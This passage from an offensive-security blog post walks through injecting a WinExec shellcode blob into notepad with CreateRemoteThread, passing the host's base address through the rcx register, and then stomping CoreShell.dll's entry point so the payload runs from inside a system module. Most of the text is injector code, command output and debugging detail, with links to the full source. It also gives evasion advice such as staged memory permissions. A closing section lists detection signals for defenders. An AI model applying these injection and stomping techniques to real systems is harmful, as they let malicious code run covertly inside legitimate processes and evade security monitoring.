    if (!hThread) { printf("CreateRemoteThread failed: %lu\n", GetLastError()); return 1; }

    // If the thread finished quickly it failed early -- report the diag code.
    DWORD wait = WaitForSingleObject(hThread, 2000);
    if (wait == WAIT_OBJECT_0) {
        DWORD exitCode;
        GetExitCodeThread(hThread, &exitCode);
        if (exitCode >= 0x11 && exitCode <= 0x18)
            printf("blob FAILED early: 0x%02X -- %s\n", exitCode, diag_name(exitCode));
        else
            printf("blob returned 0x%08X (WinExec result)\n", exitCode);
    } else {
        printf("thread still running after 2s -- blob is inside WinExec (calc should be up; WinExec returns when calc.exe closes)\n");
    }

    CloseHandle(hThread);
    CloseHandle(hProc);
    return 0;
}
```

The fix it embodies is an **entry convention**: `rcx = host EXE base, 0 = self-scan`. And `CreateRemoteThread`'s `lpParameter` lands in rcx for free on x64. No stub code, no extra bytes:

### How lpParameter Becomes RCX (and How We Proved It) 🔬

`CreateRemoteThread` doesn't *call* your start address: the kernel **creates a thread** whose start routine is your address. When that thread begins executing, it goes through `RtlUserThreadStart`, which invokes the start routine with the `lpParameter` you passed as its **sole argument**. And the x64 calling convention puts the first integer argument in **rcx**. Chain those two facts together and you get a free argument-passing channel into injected code:

<div style="max-width:580px;margin:26px auto;">
  <div style="border:1px dashed #00adb5;border-radius:999px;padding:11px 22px;text-align:center;background:rgba(0,173,181,0.06);">
    <code style="color:#eaeaea;font-size:0.88em;">CreateRemoteThread(hProc, ..., lpStartAddr, lpParameter, ...)</code>
  </div>
  <div style="text-align:center;color:#7d8794;font-size:1.15em;line-height:1;margin:10px 0;">&#9660;</div>
  <div style="background:#1f242c;border:1px solid rgba(255,255,255,0.14);border-left:3px solid #00adb5;border-radius:8px;padding:13px 18px;box-shadow:0 2px 10px rgba(0,0,0,0.30);color:#eaeaea;font-size:0.95em;line-height:1.55;text-align:center;">kernel creates thread &#8594; <code>RtlUserThreadStart(lpStartAddr, lpParameter)</code></div>
  <div style="text-align:center;color:#7d8794;font-size:1.15em;line-height:1;margin:10px 0;">&#9660;</div>
  <div style="background:#1f242c;border:1px solid rgba(255,255,255,0.14);border-left:3px solid #00adb5;border-radius:8px;padding:13px 18px;box-shadow:0 2px 10px rgba(0,0,0,0.30);color:#eaeaea;font-size:0.95em;line-height:1.55;text-align:center;">start routine invoked per the x64 ABI: first arg &#8594; <strong style="color:#00adb5;">RCX</strong></div>
  <div style="text-align:center;color:#7d8794;font-size:1.15em;line-height:1;margin:10px 0;">&#9660;</div>
  <div style="border:1px solid #3fb950;border-radius:999px;padding:11px 24px;text-align:center;background:rgba(63,185,80,0.08);color:#eaeaea;font-size:0.95em;">
    <strong style="color:#3fb950;">blob entry:</strong> <code>test rcx, rcx</code> / <code>jnz use_passed_base</code>
  </div>
</div>

The OS hands the blob the host base in a register the blob already agreed to check. 🎁

> The money shot: the blob halted at its own entry (`INT3 breakpoint at 00000182080E0000`), the push prologue and the `call $+5` / `pop rsi` PIC trick on screen, and RCX already holding notepad's base (`00007FF632FC0000`, see the `notepad.` comment). The highlighted instruction is the entry convention itself, `test rcx,rcx` / `jne`, and x64dbg already reads **Jump is taken**: rcx is non-zero, so the blob branches to `use_passed_base`. The lpParameter to rcx channel, caught in the act.

<img src="/assets/images/rcx_official_blob_capture.png" alt="x64dbg halted at the blob entry with rcx holding notepad's module base" width="1920" height="1014" />

**How I confirmed it actually worked.** Three ways, one of them completely accidental:

1. **The harness forced the issue.** The first C harness called the blob through an untyped `void(*)()` pointer. The compiler doesn't zero rcx for an untyped call; it holds **whatever garbage was in the register**. A nonzero garbage value would send the blob down the injection path with a bogus "host base". The fix was as much about exposing the convention as about fixing the call: give the function pointer a real signature and pass the argument explicitly:

   ```c
   unsigned long long (*blob)(unsigned long long) = (unsigned long long (*)(unsigned long long))sc;
   unsigned long long ret = blob(0);   /* 0 = self-scan path */
   ```

   That garbage-rcx bug is what teaches us rcx is live at blob entry: you can't have a register convention without something clobbering (or setting) that register.

2. **The failure signature matched.** When injection first "succeeded" with no calculator, the thread exited almost immediately, too fast for a real WinExec. A bounded `WaitForSingleObject` + `GetExitCodeThread` showed exit code `0x11`: the blob's *"no EXE base found"* diagnostic. That's the self-scan path failing from heap memory, exactly as predicted. It proved the blob was reaching Phase 1 and branching on rcx; it just had nothing to branch on.

3. **The positive proof.** Once we passed notepad's real module base via lpParameter, the blob found kernel32 and WinExec returned `0x21`, a value only reachable if the IAT walk started from a *valid* PE base. Garbage rcx can't produce that. The rcx channel wasn't assumed; it was tested until every alternative was ruled out.

**Where this convention stops working.** Be precise about it: rcx is only guaranteed at *call-style* entries: a normal C call, or a thread start routine via `RtlUserThreadStart`. Anything that **jumps** to your payload instead of calling it (manual mapping that transfers control directly to the EP, a ROP chain, `QueueUserAPC` semantics you haven't verified on your target build) gives you no argument contract at all. For those, put a tiny stub at the entry (e.g. `mov rcx, [rip + host_base_slot]`, 7 bytes) that loads rcx from a known location (a qword you write immediately after the payload) and fall through into the blob.

Back to the injector listing: step 4 is the line that passes the host base. `(LPVOID)base` goes in as `lpParameter`, and the x64 ABI drops it straight into rcx. The tail of `main` reads the thread's exit code after a bounded 2s wait; if the blob died early, you get the exact diag code (the `diag_name` switch at the top of the file maps 0x11 through 0x18) instead of silence.

First live run against notepad on Win11 26H2:

```
notepad PID 21696, module base 00007ff684cd0000
blob returned 0x00000021 (WinExec result)
```

0x21 = 33. WinExec returns ≤31 for errors and >31 for the child's exit code, so 33 proves the whole resolve+call chain worked. (On Win11, `calc.exe` is a stub launcher that activates the packaged Calculator app and exits immediately, which is why we get a clean exit code back at all. Close the calculator, get your session back.) 🧮

> The injector finds notepad, passes its module base to the blob via `lpParameter`, and `0x00000021` comes back. The host notepad is still sitting there in the corner; Calculator is the proof the IAT walk started from a valid PE base.

<img src="/assets/images/inject.png" alt="inject.exe console output with the notepad host and Calculator windows" width="1412" height="860" />

## Stage 3: Module Stomping, and the API Set Trap 💥

For the finale, instead of a fresh allocation, why not **stomp a benign system module** and execute the payload from inside its image? Load `CoreShell.dll` into the target via `LoadLibraryW`, locate it with `EnumProcessModules`, parse its PE headers for the entry point, overwrite the entry point with the blob, and trigger it with a thread at the EP. A preview of `modstomp_iat.cpp`:

```cpp
    // Locate the loaded module's base
    HMODULE mods[1024];
    DWORD cbNeeded;
    if (EnumProcessModules(hProc, mods, sizeof(mods), &cbNeeded)) {
        ...
        if (_stricmp(modName, "CoreShell.dll") == 0) {
            targetMod = mods[i];
        }
        ...
        void* entryPt = reinterpret_cast<void*>(reinterpret_cast<DWORD_PTR>(targetMod)
                          + ntHdr->OptionalHeader.AddressOfEntryPoint);
```

Grab the full `modstomp_iat.cpp` on Ko-fi: **[modstomp_iat.cpp full source code](https://ko-fi.com/s/e4f98d4902)**

Run it. No calculator. Again. 🤦🤦

The blob *was* finding a host base this time: CoreShell.dll's own image, since the EP lives inside it. But then Phase 1 walked CoreShell's import descriptors looking for `kernel32.dll`... and found nothing. I pulled the DLL off the test box and parsed it: **47 imports, zero of them `kernel32.dll`.** They're all `api-ms-win-core-*` API sets (plus ntdll, RPCRT4, and friends). Modern Windows system DLLs import through **API sets**; the loader resolves those to kernel32/kernelbase at load time, but the *static* import table never contains the string. The descriptor scan hit the all-zero terminator and returned diag 0x13, "no kernel32.dll in host imports."

The rule this teaches: **the host module must import kernel32.dll *by name*, or the walk finds nothing.** CRT-linked EXEs always do. Modern system DLLs don't. So the stomped module is still the *execution vehicle* (the payload runs from inside CoreShell.dll's image), but the **IAT source** becomes the target process's EXE, passed via the same rcx convention:

```cpp
    // The target process's own EXE base -- handed to the blob as its IAT
    // source. CoreShell.dll (and most modern system DLLs) import only via
    // api-ms-win-* API sets, never a literal "kernel32.dll" descriptor, so
    // the blob's self-scan of CoreShell's IAT would find nothing (diag 0x13).
    HMODULE hostBase = FindModuleBase(atoi(argv[1]));
    ...
    HANDLE hTrig = CreateRemoteThread(hProc, nullptr, 0,
        reinterpret_cast<LPTHREAD_START_ROUTINE>(entryPt),
        (LPVOID)hostBase, 0, nullptr);
```

One more wrinkle for the road: the EP lives in `.text`, which is execute-only. Check `WriteProcessMemory`'s return value, and if it's refused, flip the page with `VirtualProtectEx` around the write and restore it after. And if you build your injector with `g++`, **static-link it** (`-static`): a bare Windows box has no `libstdc++-6.dll`/`libgcc_s_seh-1.dll`, and a dynamic build fails to *start* with zero output, which looks exactly like a silent crash. Ask me how I know. 🙃

After the fixes:

```
Target EXE base (IAT source): 0x7ff684cd0000
Found CoreShell.dll base: 0x7ff9b9a10000
Entry point: 0x7ff9b9a1a3d0
Stomped 605 bytes at entry point.
Blob returned 0x21 (WinExec result)
```

Calc, from inside a stomped system module. 🎉

> The stomp injector hands the target EXE base to the blob as its IAT source, drops in our shellcode bytes over CoreShell.dll's entry point, and triggers it. `Blob returned 0x21 (WinExec result)`: the payload ran from inside a loaded system module, not a fresh allocation.

<img src="/assets/images/modstomp_iat.png" alt="modstomp_iat.exe console output with the Calculator window" width="1430" height="888" />

## The Diag Code Map

Because "it didn't work" is not a debugging strategy:

| Code | Meaning |
|------|---------|
| 0x11 | No EXE base found (backward scan failed) |
| 0x12 | Host has no import directory |
| 0x13 | No kernel32.dll in host imports (← the API set trap) |
| 0x14 | kernel32 import descriptor has no IAT |
| 0x15 | IAT exhausted, kernel32 not validated |
| 0x16 | WinExec not found in kernel32 exports |
| 0x17 | kernel32 has no export directory |
| 0x18 | kernel32 export table has no names |

## One thing worth noting for defenders reading this: 🛡️

None of this is exotic; it's all documented PE structure and standard Win32 APIs. But the *combination* leaves fingerprints worth hunting:

- **The IAT walk itself** reads import descriptors and export directories of mapped modules from a non-image context. Behavioral detection on "process enumerates another module's import/export tables without a loader context" is rare but effective.
- **Remote RWX allocations + remote threads** remain the loudest classic. Prefer staged RW→RX, and note that module stomping trades that noise for `.text` integrity violations: a loaded system module whose entry-point bytes no longer match its on-disk image is a strong indicator. Compare `.text` against the file on disk (or a known-good hash); that catches every stomp variant.
- **API-set imports are a tell in both directions.** If a module you're analyzing imports *only* `api-ms-win-*` sets and your technique assumes a literal kernel32 descriptor, adapt or pick a CRT-linked host. Attackers who forget this fail silently; that failure itself can be a hunt signal (injected threads that exit within milliseconds with a small exit code).
- **WinExec is ancient but still unmonitored**: it's not in most "suspicious API" lists because everyone assumes it's dead. The Win11 stub-launcher behavior (calc.exe exits immediately with a small code) is itself a quirk worth knowing when triaging.
- Small thread exit codes in the 0x11 through 0x18 range are a *diagnostic channel*: flat shellcode can't log, so it returns. Treat anomalously small exit codes from freshly-created remote threads as suspicious in their own right.

## Wrap-Up 📦

The full arc: A kernel32 locator → extended to a basic WinExec chain → injected into notepad via the rcx convention → delivered from inside a stomped CoreShell.dll, after learning that API-set imports give a naive IAT walk nothing to find. The PEB didn't even get a look in. 😼

All source code (the NASM locator, the WinExec chain, the injection injector, the harnesses):

**[Source Code](https://github.com/g3tsyst3m/CodefromBlog/tree/main/2026-12-31-No%20PEB%20No%20Problem%20-%20Walking%20the%20IAT%20Straight%20to%20Kernel32!)** 

Build pipeline for the curious: `nasm -f bin` → embed the blob into a C header → `x86_64-w64-mingw32-gcc/g++ -static -Wl,--subsystem,console` → run on the Windows box. Three ASLR re-runs per change, every time.

## Bonus Content for Members! 💎

🎁 **All Tiers** 🎁


[Module stomping to Execute our IAT payload!](https://ko-fi.com/s/e4f98d4902)

See you in the next one! ✌️

<div style="text-align: right;">

<b>Sponsored By:</b><br>

<img width="200" height="130" alt="image" src="https://raw.githubusercontent.com/g3tsyst3m/g3tsyst3m.github.io/refs/heads/master/assets/images/anyrun.png" />

<img width="200" height="130" alt="image" src="https://raw.githubusercontent.com/g3tsyst3m/g3tsyst3m.github.io/refs/heads/master/assets/images/vector35.png" />

</div>
